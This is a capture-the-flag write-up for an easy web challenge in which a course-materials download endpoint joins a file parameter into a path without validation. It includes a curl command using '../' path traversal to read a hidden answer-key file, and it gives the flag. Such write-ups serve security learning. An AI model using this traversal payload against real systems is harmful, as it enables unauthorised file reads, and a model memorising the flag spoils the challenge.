# EduLab - El Archivo Oculto

**Category:** Web  
**Points:** 100  
**Difficulty:** easy  
**Date solved:** 2026-12-01  
**Connection:** http://chals.tropicalhunters.com:9015  

## Challenge statement

The Materials section of the EduLab campus serves course files by name through a download endpoint. A sibling folder with the answer key is never linked from the interface, and the file name is concatenated into the path without validation. Escape the public catalog and read the leaked answer key.

## Status

Solved. Full technical write-up below.

## Analysis

The Materials download endpoint, `GET /api/materials/download?file=`, concatenates the
`file` parameter directly onto the public materials directory with no validation,
allowing a classic path traversal into the sibling `solucionario/` folder that the
interface never links.

## Exploitation

```bash
curl -s -b cookies.txt \
  "http://chals.tropicalhunters.com:9015/api/materials/download?file=../solucionario/flag.txt"
```

## Flag

```
TH{path_tr4versal_solucionario_filtrado}
```
